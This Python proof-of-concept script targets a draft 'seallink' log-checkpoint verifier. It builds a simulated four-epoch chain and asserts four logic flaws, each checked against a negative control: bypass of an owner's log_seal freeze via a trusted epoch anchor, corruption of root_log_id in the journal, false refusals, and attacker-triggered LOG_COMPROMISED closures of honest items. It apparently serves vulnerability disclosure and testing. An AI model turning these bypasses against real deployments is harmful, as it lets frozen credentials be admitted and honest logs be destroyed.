#!/usr/bin/env python3
"""
PoC 01 — Surface 1 (0x14 TrustedEpochAnchor + Multi-Hop Handover Lineage + 0x0b(log_seal)):
Empirically demonstrates FOUR coupled vulnerabilities on unmodified v1.0.0-draft.20 (e28f381)
with strict Draft 2020-12 JSON Schema validation enabled (enforce_schemas=True, require_jsonschema=True):

  1A. Non-terminal TEA(L2, root_log_id=L0, predecessor_log_id=L1) -> L3:
      - Owner 0x0b(role="log_seal", log_id=L0) freeze BYPASS (ADMIT instead of CRED_ISSUER_CLOSED)!
      - Corrupted root_log_id = L1 (instead of L0) persisted into FencedJournal log-head!
      - False refusal CHAIN_FRAME_INVALID when policy pins expected_log_id = L0!
  1B. Terminal TEA(L2, root_log_id=L0, predecessor_log_id=L1, terminal=True) -> L3:
      - Owner 0x0b(role="log_seal", log_id=L1) freeze BYPASS (ADMIT instead of CRED_ISSUER_CLOSED)
        even though L1 is explicitly pinned in TEA.predecessor_log_id!
  1C. verify_log_fraud with TEA(L2, root_log_id=L0, predecessor_log_id=L1):
      - Post-freeze attacker with stolen log_seal key triggers durable LOG_COMPROMISED on L2
        (retroactively killing 100% of honest pre-freeze L2 items) because verify_log_fraud omits
        TEA.predecessor_log_id (L1) from valid_lids and misses 0x0b(role="log_seal", log_id=L1)!
  1D. Multi-hop cold Pass-2 hop_lh_bodies root_log_id journal poisoning (L0 -> L1 -> L2 -> L3):
      - Even WITHOUT TEA, cold verify_log_checkpoint(L3, predecessor_chain=[L2, L1, L0]) persists
        j.log_heads[L2]["root_log_id"] == L1 (instead of L0)!
      - With TEA(L1, root_log_id=L0, terminal=True), cold L3 poisons j.log_heads[L2]["root_log_id"] = L1,
        causing subsequent L2 verification to falsely refuse expected_log_id=L0 AND bypass 0x0b(log_id=L0)!
"""
from __future__ import annotations

import copy
import sys
from pathlib import Path
from typing import Any

WORKTREE_TOOLS = str(Path(__file__).resolve().parents[2] / "tools")
sys.path.insert(0, WORKTREE_TOOLS)

import seallink_ref as sl
import seallink_verifier as sv

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
J_SCOPE = ("main", GENESIS)


def _h32(lbl: str) -> str:
    return sl.sha256(f"poc01-{lbl}".encode("utf-8")).hex()


def _bh(h: int) -> str:
    return sl.sha256(f"poc01-blk-{h}".encode("utf-8")).hex()


def _kp(lbl: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc01:{lbl}")
    return {"sk": sk, "xonly": sl.xonly_pubkey(sk), "comp": sl.compressed_pubkey(sk)}


def _spk_hex(pol: dict[str, Any]) -> str:
    return sl.compile_script_policy(pol)[0].hex()


def _add_tx(
    ch: dict[str, Any],
    txid: str,
    h: int,
    outputs: dict[str, Any],
    *,
    inputs: list[dict[str, Any]],
    opreturn_hex: str | None = None,
) -> None:
    bh = _bh(h)
    ch["blocks"][bh] = h
    outs = copy.deepcopy(outputs)
    if opreturn_hex is not None:
        outs["0"] = {"script_pubkey_hex": opreturn_hex, "value_sat": 0}
    tx: dict[str, Any] = {
        "block_hash": bh,
        "confirmed_height": h,
        "inputs": copy.deepcopy(inputs),
        "outputs": outs,
    }
    if opreturn_hex is not None:
        tx["opreturn_hex"] = opreturn_hex
    ch["txs"][txid] = tx


def _build_4_epoch_chain(role: str = "notary") -> dict[str, Any]:
    """Build a physically consistent, Draft 2020-12 schema-valid L0 -> L1 -> L2 -> L3 handover chain."""
    tip_h = 750000
    now = 1770000000
    ch: dict[str, Any] = {
        "best_header_height": tip_h,
        "blocks": {_bh(tip_h): tip_h},
        "clock_watermark": now - 10,
        "comparison_peers": [{"hash_at_tip": _bh(tip_h), "healthy": True, "height": tip_h}],
        "genesis": GENESIS,
        "in_ibd": False,
        "names": {},
        "network": "main",
        "node_reachable": True,
        "now": now,
        "observation_bracket": {
            "consistent": True,
            "end": {"hash": _bh(tip_h), "height": tip_h},
            "start": {"hash": _bh(tip_h), "height": tip_h},
        },
        "tip_first_sight": now - 60,
        "tip_hash": _bh(tip_h),
        "tip_header_time": now - 60,
        "tip_height": tip_h,
        "txindex": True,
        "txs": {},
    }

    k_own = _kp("iss-own")
    k_role = _kp("iss-role")
    k_seal = _kp("log-seal")
    own_pol = {"kind": "key", "pk": k_own["comp"]}
    seal_pol = {"kind": "key", "pk": k_seal["comp"]}
    seal_spk = _spk_hex(seal_pol)
    iss_name = "id/notary-audit"
    iss_reg = {"txid": _h32("iss-reg"), "vout": 0}
    val_obj = {"link": {role: k_role["xonly"]}}
    nrec = sv.make_name_history(
        iss_name, iss_reg, own_pol, val_obj, first_height=748000, update_height=749000
    )
    for u in nrec["updates"]:
        uh = int(u["confirmed_height"])
        ubh = _bh(uh)
        u["block_hash"] = ubh
        ch["blocks"][ubh] = uh
    ch["names"][iss_name] = nrec
    iss_pin = {
        "name": iss_name,
        "owner_policy": own_pol,
        "registration": iss_reg,
        "role_policy": {"m": 1, "pks": [k_role["xonly"]]},
    }

    # Genesis funding UTXO for L0
    fund_tx = _h32("fund-tx")
    gen_tx = _h32("l0-gen-tx")
    _add_tx(ch, fund_tx, 749100, {"0": {"script_pubkey_hex": seal_spk}}, inputs=[sv.make_segwit_input(_h32("cb0"), 0, witness_extra=[k_seal["comp"]], prevout_script_pubkey_hex=seal_spk)])
    _add_tx(
        ch,
        gen_tx,
        749110,
        {"0": {"script_pubkey_hex": seal_spk}},
        inputs=[sv.make_segwit_input(fund_tx, 0, witness_extra=[k_seal["comp"]], prevout_script_pubkey_hex=seal_spk)],
    )
    l0_gen_op = {"txid": gen_tx, "vout": 0}

    def _make_epoch(
        tag: str,
        gen_op: dict[str, Any],
        pred_lid: str | None,
        pred_dr: str | None,
        h1: int,
        h2: int | None,
        *,
        terminate: bool = True,
    ) -> dict[str, Any]:
        lid = sl.compute_log_id(
            "main", GENESIS, role, iss_name, iss_reg, gen_op,
            predecessor_log_id=pred_lid, predecessor_terminal_denials_root=pred_dr,
        )
        dr = pred_dr if pred_dr is not None else sl.SMT_EMPTY_ROOT
        cp1_p: dict[str, Any] = {
            "batch_count": 0,
            "batch_root": sl.EMPTY_BATCH_ROOT,
            "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
            "cumulative_entries_count": 0,
            "denials_root": dr,
            "genesis": GENESIS,
            "genesis_seal_outpoint": gen_op,
            "issuer": iss_pin,
            "log_id": lid,
            "network": "main",
            "next_log_policy": seal_pol,
            "next_log_vout": 1,
            "prev_log_outpoint": gen_op,
            "role": role,
            "seq": 1,
            "terminal": False,
            "type": "seallink-log-checkpoint/1",
        }
        if pred_lid is not None:
            cp1_p["predecessor_log_id"] = pred_lid
            cp1_p["predecessor_terminal_denials_root"] = pred_dr
        cp1_env = sl.sign_envelope(cp1_p, [k_role["sk"]])
        assert sv.validate_against_schema("schemas/log.schema.json#/$defs/LogCheckpoint", cp1_env, require_jsonschema=True) is None
        cp1_tx = _h32(f"{tag}-cp1-tx")
        ch["txs"][gen_op["txid"]]["outputs"][str(gen_op["vout"])]["spent_by_txid"] = cp1_tx
        _add_tx(
            ch,
            cp1_tx,
            h1,
            {"1": {"script_pubkey_hex": seal_spk}},
            inputs=[sv.make_segwit_input(gen_op["txid"], gen_op["vout"], witness_extra=[k_seal["comp"]], prevout_script_pubkey_hex=seal_spk)],
            opreturn_hex=sl.encode_opreturn(0x14, sl.content_addr(cp1_env)).hex(),
        )
        out: dict[str, Any] = {
            "log_id": lid,
            "gen_op": gen_op,
            "pred_lid": pred_lid,
            "pred_dr": pred_dr,
            "cp1_env": cp1_env,
            "cp1_tx": cp1_tx,
            "cp1_sid": sl.checkpoint_state_id(cp1_p),
            "cp1_h": h1,
        }
        if terminate:
            assert h2 is not None
            cp1_sid = out["cp1_sid"]
            cp2_p: dict[str, Any] = {
                "batch_count": 0,
                "batch_root": sl.EMPTY_BATCH_ROOT,
                "checkpoints_root": sl.ckpt_leaf(1, cp1_sid).hex(),
                "cumulative_entries_count": 0,
                "denials_root": dr,
                "genesis": GENESIS,
                "genesis_seal_outpoint": gen_op,
                "handover_next_policy": seal_pol,
                "handover_next_vout": 1,
                "issuer": iss_pin,
                "log_id": lid,
                "network": "main",
                "prev_checkpoint_id": cp1_sid,
                "prev_log_outpoint": {"txid": cp1_tx, "vout": 1},
                "role": role,
                "seq": 2,
                "terminal": True,
                "type": "seallink-log-checkpoint/1",
            }
            if pred_lid is not None:
                cp2_p["predecessor_log_id"] = pred_lid
            cp2_env = sl.sign_envelope(cp2_p, [k_role["sk"]])
            assert sv.validate_against_schema("schemas/log.schema.json#/$defs/LogCheckpoint", cp2_env, require_jsonschema=True) is None
            cp2_tx = _h32(f"{tag}-cp2-tx")
            ch["txs"][cp1_tx]["outputs"]["1"]["spent_by_txid"] = cp2_tx
            _add_tx(
                ch,
                cp2_tx,
                h2,
                {"1": {"script_pubkey_hex": seal_spk}},
                inputs=[sv.make_segwit_input(cp1_tx, 1, witness_extra=[k_seal["comp"]], prevout_script_pubkey_hex=seal_spk)],
                opreturn_hex=sl.encode_opreturn(0x14, sl.content_addr(cp2_env)).hex(),
            )
            out.update({
                "cp2_env": cp2_env,
                "cp2_tx": cp2_tx,
                "cp2_sid": sl.checkpoint_state_id(cp2_p),
                "cp2_h": h2,
            })
        return out

    e0 = _make_epoch("l0", l0_gen_op, None, None, 749200, 749210, terminate=True)
    e1 = _make_epoch("l1", {"txid": e0["cp2_tx"], "vout": 1}, e0["log_id"], sl.SMT_EMPTY_ROOT, 749300, 749310, terminate=True)
    e2 = _make_epoch("l2", {"txid": e1["cp2_tx"], "vout": 1}, e1["log_id"], sl.SMT_EMPTY_ROOT, 749400, 749410, terminate=True)
    e3 = _make_epoch("l3", {"txid": e2["cp2_tx"], "vout": 1}, e2["log_id"], sl.SMT_EMPTY_ROOT, 749500, None, terminate=False)

    return {
        "ch": ch,
        "role": role,
        "iss_name": iss_name,
        "iss_reg": iss_reg,
        "iss_pin": iss_pin,
        "own_pol": own_pol,
        "seal_pol": seal_pol,
        "seal_spk": seal_spk,
        "k_own": k_own,
        "k_role": k_role,
        "k_seal": k_seal,
        "e0": e0,
        "e1": e1,
        "e2": e2,
        "e3": e3,
    }


def _append_log_seal_freeze(fx: dict[str, Any], ch: dict[str, Any], *, target_log_id: str | None, h_c: int, h_incl: int, tag: str) -> None:
    """Append a genuine owner-authored SIGHASH_ALL 0x0b(role='log_seal', log_id?) NAME_UPDATE to ch."""
    nrec = ch["names"][fx["iss_name"]]
    prev_u = nrec["updates"][-1]
    n_in = {"txid": prev_u["txid"], "vout": prev_u["vout"]}
    brk_obj: dict[str, Any] = {
        "genesis": GENESIS,
        "h_c": h_c,
        "issuer": {"name": fx["iss_name"], "registration": fx["iss_reg"]},
        "name_input": n_in,
        "role": "log_seal",
        "type": "seallink-credential-break/1",
    }
    if target_log_id is not None:
        brk_obj["log_id"] = target_log_id
    assert sv.validate_against_schema("schemas/credential.schema.json#/$defs/CredentialBreak", brk_obj, require_jsonschema=True) is None
    opret_0b = sl.encode_opreturn(0x0B, sl.signing_digest(brk_obj).hex(), h_c=h_c).hex()
    bh = _bh(h_incl)
    ch["blocks"][bh] = h_incl
    nrec["updates"].append({
        "block_hash": bh,
        "confirmed_height": h_incl,
        "op": "NAME_UPDATE",
        "opreturn_hex": opret_0b,
        "output_script_hex": prev_u["output_script_hex"],
        "owner_policy": fx["own_pol"],
        "prev_input": {
            "sighash_bytes": [0x01],
            "txid": prev_u["txid"],
            "vout": prev_u["vout"],
            "witness_policy": fx["own_pol"],
        },
        "txid": _h32(f"upd-0b-{tag}"),
        "vout": 0,
    })


def main() -> None:
    assert sv.jsonschema_available(), "jsonschema MUST be available"
    v = sv.Tier1Verifier(enforce_schemas=True, require_jsonschema=True)
    fx = _build_4_epoch_chain()
    e0, e1, e2, e3 = fx["e0"], fx["e1"], fx["e2"], fx["e3"]

    tea_l2_nt = {
        "checkpoint_state_id": e2["cp1_sid"],
        "checkpoint_txid": e2["cp1_tx"],
        "denials_root": sl.SMT_EMPTY_ROOT,
        "genesis_seal_outpoint": e2["gen_op"],
        "issuer_name": fx["iss_name"],
        "issuer_registration": fx["iss_reg"],
        "log_id": e2["log_id"],
        "next_log_policy": fx["seal_pol"],
        "next_log_vout": 1,
        "predecessor_log_id": e1["log_id"],
        "predecessor_terminal_denials_root": sl.SMT_EMPTY_ROOT,
        "root_log_id": e0["log_id"],
        "seq": 1,
        "terminal": False,
    }
    tea_l2_term = {
        "checkpoint_state_id": e2["cp2_sid"],
        "checkpoint_txid": e2["cp2_tx"],
        "denials_root": sl.SMT_EMPTY_ROOT,
        "genesis_seal_outpoint": e2["gen_op"],
        "handover_next_policy": fx["seal_pol"],
        "handover_next_vout": 1,
        "issuer_name": fx["iss_name"],
        "issuer_registration": fx["iss_reg"],
        "log_id": e2["log_id"],
        "predecessor_log_id": e1["log_id"],
        "predecessor_terminal_denials_root": sl.SMT_EMPTY_ROOT,
        "root_log_id": e0["log_id"],
        "seq": 2,
        "terminal": True,
    }
    tea_l1_term = {
        "checkpoint_state_id": e1["cp2_sid"],
        "checkpoint_txid": e1["cp2_tx"],
        "denials_root": sl.SMT_EMPTY_ROOT,
        "genesis_seal_outpoint": e1["gen_op"],
        "handover_next_policy": fx["seal_pol"],
        "handover_next_vout": 1,
        "issuer_name": fx["iss_name"],
        "issuer_registration": fx["iss_reg"],
        "log_id": e1["log_id"],
        "predecessor_log_id": e0["log_id"],
        "predecessor_terminal_denials_root": sl.SMT_EMPTY_ROOT,
        "root_log_id": e0["log_id"],
        "seq": 2,
        "terminal": True,
    }
    for nm, tea_obj in [("tea_l2_nt", tea_l2_nt), ("tea_l2_term", tea_l2_term), ("tea_l1_term", tea_l1_term)]:
        err = sv.validate_against_schema("schemas/log.schema.json#/$defs/TrustedEpochAnchor", tea_obj, require_jsonschema=True)
        assert err is None, f"{nm} schema error: {err}"

    pred_l2_only = [{"checkpoint": e2["cp2_env"], "checkpoint_txid": e2["cp2_tx"]}]
    pred_full = [
        {"checkpoint": e2["cp2_env"], "checkpoint_txid": e2["cp2_tx"]},
        {"checkpoint": e1["cp2_env"], "checkpoint_txid": e1["cp2_tx"]},
        {"checkpoint": e0["cp2_env"], "checkpoint_txid": e0["cp2_tx"]},
    ]
    for pt in pred_full:
        assert sv.validate_against_schema("schemas/log.schema.json#/$defs/PredecessorTerminalCheckpoint", pt, require_jsonschema=True) is None

    # =========================================================================
    # 1A: Non-terminal TEA(L2, root_log_id=L0, pred=L1) -> L3
    # =========================================================================
    ch_1a_frz = copy.deepcopy(fx["ch"])
    # Owner freezes L0 at h_c=749450 (AFTER L2_term at 749410, BEFORE L3_seq1 at 749500)
    _append_log_seal_freeze(fx, ch_1a_frz, target_log_id=e0["log_id"], h_c=749450, h_incl=749460, tag="1a-l0")

    # POSITIVE EXPLOIT 1A-i: verify_log_checkpoint(L3) WITH TEA_L2_nt BYPASSES 0x0b(log_seal, log_id=L0)!
    res_1a_exploit = v.verify_log_checkpoint(
        e3["cp1_env"], e3["cp1_tx"], sv.ChainView(ch_1a_frz),
        predecessor_chain=pred_l2_only, trusted_epoch_anchor=tea_l2_nt,
    )
    print(f"[1A-i EXPLOIT] L3 with TEA_L2_nt under 0x0b(log_seal, log_id=L0): verdict={res_1a_exploit.verdict} refusal={res_1a_exploit.refusal_code} root_log_id={res_1a_exploit.details.get('root_log_id')} (expected L0={e0['log_id'][:12]}.., got L1={e1['log_id'][:12]}..)")
    assert res_1a_exploit.verdict == "ADMIT", f"Expected exploit ADMIT, got {res_1a_exploit}"
    assert res_1a_exploit.details["root_log_id"] == e1["log_id"], "Expected corrupted root_log_id == L1"

    # NEGATIVE CONTROL 1A-i: Same chain & freeze WITHOUT TEA (cold full chain) REFUSES CRED_ISSUER_CLOSED!
    res_1a_ctrl = v.verify_log_checkpoint(
        e3["cp1_env"], e3["cp1_tx"], sv.ChainView(ch_1a_frz),
        predecessor_chain=pred_full,
    )
    print(f"[1A-i CONTROL] L3 cold full chain under 0x0b(log_seal, log_id=L0): verdict={res_1a_ctrl.verdict} refusal={res_1a_ctrl.refusal_code}")
    assert res_1a_ctrl.verdict == "REFUSE" and res_1a_ctrl.refusal_code == "CRED_ISSUER_CLOSED"

    # POSITIVE EXPLOIT 1A-ii: On unfrozen honest chain, expected_log_id=L0 FALSELY REFUSES + journal persists corrupted root_log_id=L1!
    j_1a = sv.FencedJournal(_h32("j-1a"), chain_scope=J_SCOPE)
    res_1a_j = v.verify_log_checkpoint(
        e3["cp1_env"], e3["cp1_tx"], sv.ChainView(fx["ch"]),
        predecessor_chain=pred_l2_only, trusted_epoch_anchor=tea_l2_nt, journal=j_1a,
    )
    assert res_1a_j.verdict == "ADMIT"
    assert j_1a.log_heads[e3["log_id"]]["root_log_id"] == e1["log_id"] != e0["log_id"]
    res_1a_exp_l0 = v.verify_log_checkpoint(
        e3["cp1_env"], e3["cp1_tx"], sv.ChainView(fx["ch"]),
        predecessor_chain=pred_l2_only, trusted_epoch_anchor=tea_l2_nt, expected_log_id=e0["log_id"],
    )
    print(f"[1A-ii EXPLOIT] Honest L3 with TEA_L2_nt + expected_log_id=L0: verdict={res_1a_exp_l0.verdict} refusal={res_1a_exp_l0.refusal_code}; j.log_heads[L3].root_log_id==L1? {j_1a.log_heads[e3['log_id']]['root_log_id'] == e1['log_id']}")
    assert res_1a_exp_l0.verdict == "REFUSE" and res_1a_exp_l0.refusal_code == "CHAIN_FRAME_INVALID"

    # NEGATIVE CONTROL 1A-ii: L2_term directly with TEA_L2_nt + expected_log_id=L0 ADMITS with root_log_id=L0!
    res_1a_ctrl2 = v.verify_log_checkpoint(
        e2["cp2_env"], e2["cp2_tx"], sv.ChainView(fx["ch"]),
        is_head=False, trusted_epoch_anchor=tea_l2_nt, expected_log_id=e0["log_id"],
    )
    print(f"[1A-ii CONTROL] Honest L2_term with TEA_L2_nt + expected_log_id=L0: verdict={res_1a_ctrl2.verdict} root_log_id==L0? {res_1a_ctrl2.details.get('root_log_id') == e0['log_id']}")
    assert res_1a_ctrl2.verdict == "ADMIT" and res_1a_ctrl2.details["root_log_id"] == e0["log_id"]

    # =========================================================================
    # 1B: Terminal TEA(L2, root_log_id=L0, pred=L1, terminal=True) -> L3
    # =========================================================================
    ch_1b_frz = copy.deepcopy(fx["ch"])
    # Owner freezes L1 (explicitly TEA_L2_term.predecessor_log_id!) at h_c=749405 (BEFORE L2_term 749410 AND BEFORE L3 749500!)
    _append_log_seal_freeze(fx, ch_1b_frz, target_log_id=e1["log_id"], h_c=749405, h_incl=749415, tag="1b-l1")

    # POSITIVE EXPLOIT 1B: verify_log_checkpoint(L3) WITH TEA_L2_term BYPASSES 0x0b(log_seal, log_id=L1)!
    res_1b_exploit = v.verify_log_checkpoint(
        e3["cp1_env"], e3["cp1_tx"], sv.ChainView(ch_1b_frz),
        trusted_epoch_anchor=tea_l2_term,
    )
    print(f"[1B EXPLOIT] L3 with TEA_L2_term under 0x0b(log_seal, log_id=L1): verdict={res_1b_exploit.verdict} refusal={res_1b_exploit.refusal_code}")
    assert res_1b_exploit.verdict == "ADMIT", f"Expected exploit ADMIT, got {res_1b_exploit}"

    # NEGATIVE CONTROL 1B: Exact same chain & freeze on L2_term directly (anchor_matches_this_log=True) OR cold L3 REFUSES CRED_ISSUER_CLOSED!
    res_1b_ctrl_l2 = v.verify_log_checkpoint(
        e2["cp2_env"], e2["cp2_tx"], sv.ChainView(ch_1b_frz),
        is_head=False, trusted_epoch_anchor=tea_l2_term,
    )
    res_1b_ctrl_cold = v.verify_log_checkpoint(
        e3["cp1_env"], e3["cp1_tx"], sv.ChainView(ch_1b_frz),
        predecessor_chain=pred_full,
    )
    print(f"[1B CONTROL] L2_term with TEA_L2_term -> {res_1b_ctrl_l2.refusal_code}; L3 cold full chain -> {res_1b_ctrl_cold.refusal_code}")
    assert res_1b_ctrl_l2.verdict == "REFUSE" and res_1b_ctrl_l2.refusal_code == "CRED_ISSUER_CLOSED"
    assert res_1b_ctrl_cold.verdict == "REFUSE" and res_1b_ctrl_cold.refusal_code == "CRED_ISSUER_CLOSED"

    # =========================================================================
    # 1C: verify_log_fraud with TEA(L2, root_log_id=L0, pred=L1) misses 0x0b(log_seal, log_id=L1)
    # =========================================================================
    ch_1c = copy.deepcopy(fx["ch"])
    # Replace L2_cp2 with a post-freeze attacker raw malformed spend of (L2_cp1_tx, 1) at h=749450!
    ch_1c["txs"].pop(e2["cp2_tx"], None)
    ch_1c["txs"].pop(e3["cp1_tx"], None)
    raw_bad = b'{"bad":1,"bad":2}'
    bad_l2_tx = _h32("1c-bad-l2-raw")
    ch_1c["txs"][e2["cp1_tx"]]["outputs"]["1"]["spent_by_txid"] = bad_l2_tx
    _add_tx(
        ch_1c,
        bad_l2_tx,
        749450,
        {"1": {"script_pubkey_hex": fx["seal_spk"]}},
        inputs=[sv.make_segwit_input(e2["cp1_tx"], 1, witness_extra=[fx["k_seal"]["comp"]], prevout_script_pubkey_hex=fx["seal_spk"])],
        opreturn_hex=sl.encode_opreturn(0x14, sl.sha256(raw_bad).hex()).hex(),
    )
    # Owner already froze L1 (propagating to L2!) at h_c=749420 BEFORE attacker's 749450 spend!
    _append_log_seal_freeze(fx, ch_1c, target_log_id=e1["log_id"], h_c=749420, h_incl=749425, tag="1c-l1")

    fraud_1c = {
        "cp_next_raw_hex": raw_bad.hex(),
        "cp_next_txid": bad_l2_tx,
        "cp_prev": e2["cp1_env"],
        "cp_prev_txid": e2["cp1_tx"],
        "fraud_mode": "invalid_checkpoint_chain",
        "genesis": GENESIS,
        "genesis_seal_outpoint": e2["gen_op"],
        "log_id": e2["log_id"],
        "network": "main",
        "predecessor_log_id": e1["log_id"],
        "role": "notary",
        "type": "seallink-log-fraud/1",
    }
    assert sv.validate_against_schema("schemas/log.schema.json#/$defs/LogFraudProof", fraud_1c, require_jsonschema=True) is None

    # POSITIVE EXPLOIT 1C: verify_log_fraud WITH TEA_L2_nt ADMITS and writes LOG_COMPROMISED on frozen L2!
    j_1c_exp = sv.FencedJournal(_h32("j-1c-exp"), chain_scope=J_SCOPE)
    res_1c_exp = v.verify_log_fraud(fraud_1c, sv.ChainView(ch_1c), journal=j_1c_exp, trusted_epoch_anchor=tea_l2_nt)
    cl_l2_exp = j_1c_exp.lookup_closure({"log_id": e2["log_id"], "role": "notary", "subject_kind": "log"})
    print(f"[1C EXPLOIT] Post-freeze attacker verify_log_fraud(L2) WITH TEA_L2_nt: verdict={res_1c_exp.verdict} closure={cl_l2_exp.get('cause') if cl_l2_exp else None}")
    assert res_1c_exp.verdict == "ADMIT" and cl_l2_exp is not None and cl_l2_exp["cause"] == "LOG_COMPROMISED"
    # Verify honest pre-freeze L2_cp1 (h=749400 < h_c=749420) is NOW retroactively killed with LOG_COMPROMISED!
    res_1c_victim = v.verify_log_checkpoint(e2["cp1_env"], e2["cp1_tx"], sv.ChainView(ch_1c), journal=j_1c_exp, trusted_epoch_anchor=tea_l2_nt)
    print(f"[1C IMPACT] Honest pre-freeze L2_cp1 (h=749400 < h_c=749420) after exploit: verdict={res_1c_victim.verdict} refusal={res_1c_victim.refusal_code}")
    assert res_1c_victim.verdict == "REFUSE" and res_1c_victim.refusal_code == "LOG_COMPROMISED"

    # NEGATIVE CONTROL 1C: Same fraud proof WITHOUT TEA (passing predecessor_chain=[L1_term, L0_term]) REFUSES CRED_ISSUER_CLOSED & leaves pre-freeze L2_cp1 ALIVE!
    fraud_1c_ctrl = {
        **fraud_1c,
        "predecessor_chain": [
            {"checkpoint": e1["cp2_env"], "checkpoint_txid": e1["cp2_tx"]},
            {"checkpoint": e0["cp2_env"], "checkpoint_txid": e0["cp2_tx"]},
        ],
    }
    assert sv.validate_against_schema("schemas/log.schema.json#/$defs/LogFraudProof", fraud_1c_ctrl, require_jsonschema=True) is None
    j_1c_ctrl = sv.FencedJournal(_h32("j-1c-ctrl"), chain_scope=J_SCOPE)
    res_1c_ctrl = v.verify_log_fraud(fraud_1c_ctrl, sv.ChainView(ch_1c), journal=j_1c_ctrl)
    cl_l2_ctrl = j_1c_ctrl.lookup_closure({"log_id": e2["log_id"], "role": "notary", "subject_kind": "log"})
    print(f"[1C CONTROL] Same fraud proof WITHOUT TEA: verdict={res_1c_ctrl.verdict} refusal={res_1c_ctrl.refusal_code} LOG_COMPROMISED={cl_l2_ctrl}")
    assert res_1c_ctrl.verdict == "REFUSE" and res_1c_ctrl.refusal_code == "CRED_ISSUER_CLOSED" and cl_l2_ctrl is None
    res_1c_alive = v.verify_log_checkpoint(e2["cp1_env"], e2["cp1_tx"], sv.ChainView(ch_1c), journal=j_1c_ctrl, trusted_epoch_anchor=tea_l2_nt)
    print(f"[1C CONTROL] Honest pre-freeze L2_cp1 remains ALIVE: verdict={res_1c_alive.verdict} frozen={res_1c_alive.details.get('frozen_by_log_seal')}")
    assert res_1c_alive.verdict == "ADMIT" and res_1c_alive.details["frozen_by_log_seal"] is True

    # =========================================================================
    # 1D: Multi-hop cold Pass-2 hop_lh_bodies root_log_id journal poisoning (NO TEA + WITH TEA_L1_term)
    # =========================================================================
    j_1d_notea = sv.FencedJournal(_h32("j-1d-notea"), chain_scope=J_SCOPE)
    res_1d_notea = v.verify_log_checkpoint(
        e3["cp1_env"], e3["cp1_tx"], sv.ChainView(fx["ch"]),
        predecessor_chain=pred_full, journal=j_1d_notea,
    )
    assert res_1d_notea.verdict == "ADMIT"
    print(f"[1D-i EXPLOIT (NO TEA)] j.log_heads[L2].root_log_id={j_1d_notea.log_heads[e2['log_id']]['root_log_id'][:12]}.. (expected L0={e0['log_id'][:12]}.., got L1={e1['log_id'][:12]}..)")
    assert j_1d_notea.log_heads[e2["log_id"]]["root_log_id"] == e1["log_id"] != e0["log_id"]

    # Cascade with TEA_L1_term:
    j_1d_tea = sv.FencedJournal(_h32("j-1d-tea"), chain_scope=J_SCOPE)
    res_1d_warm = v.verify_log_checkpoint(
        e3["cp1_env"], e3["cp1_tx"], sv.ChainView(fx["ch"]),
        predecessor_chain=pred_l2_only, trusted_epoch_anchor=tea_l1_term, journal=j_1d_tea,
    )
    assert res_1d_warm.verdict == "ADMIT"
    assert j_1d_tea.log_heads[e2["log_id"]]["root_log_id"] == e1["log_id"] != e0["log_id"]
    # Subsequent verification of L2_term against poisoned j_1d_tea + TEA_L1_term + expected_log_id=L0 FALSELY REFUSES!
    res_1d_poisoned = v.verify_log_checkpoint(
        e2["cp2_env"], e2["cp2_tx"], sv.ChainView(fx["ch"]),
        is_head=False, trusted_epoch_anchor=tea_l1_term, expected_log_id=e0["log_id"], journal=j_1d_tea,
    )
    # NEGATIVE CONTROL 1D: Same call on clean journal ADMITS with root_log_id == L0!
    j_1d_clean = sv.FencedJournal(_h32("j-1d-clean"), chain_scope=J_SCOPE)
    res_1d_clean = v.verify_log_checkpoint(
        e2["cp2_env"], e2["cp2_tx"], sv.ChainView(fx["ch"]),
        is_head=False, trusted_epoch_anchor=tea_l1_term, expected_log_id=e0["log_id"], journal=j_1d_clean,
    )
    print(f"[1D-ii EXPLOIT] L2_term after poisoned journal + expected_log_id=L0 -> {res_1d_poisoned.verdict}/{res_1d_poisoned.refusal_code}")
    print(f"[1D-ii CONTROL] L2_term on clean journal + expected_log_id=L0 -> {res_1d_clean.verdict} root_log_id==L0? {res_1d_clean.details.get('root_log_id') == e0['log_id']}")
    assert res_1d_poisoned.verdict == "REFUSE" and res_1d_poisoned.refusal_code == "CHAIN_FRAME_INVALID"
    assert res_1d_clean.verdict == "ADMIT" and res_1d_clean.details["root_log_id"] == e0["log_id"]

    print("ALL PoC 01 EXPLOITS & NEGATIVE CONTROLS PASSED!")


if __name__ == "__main__":
    main()
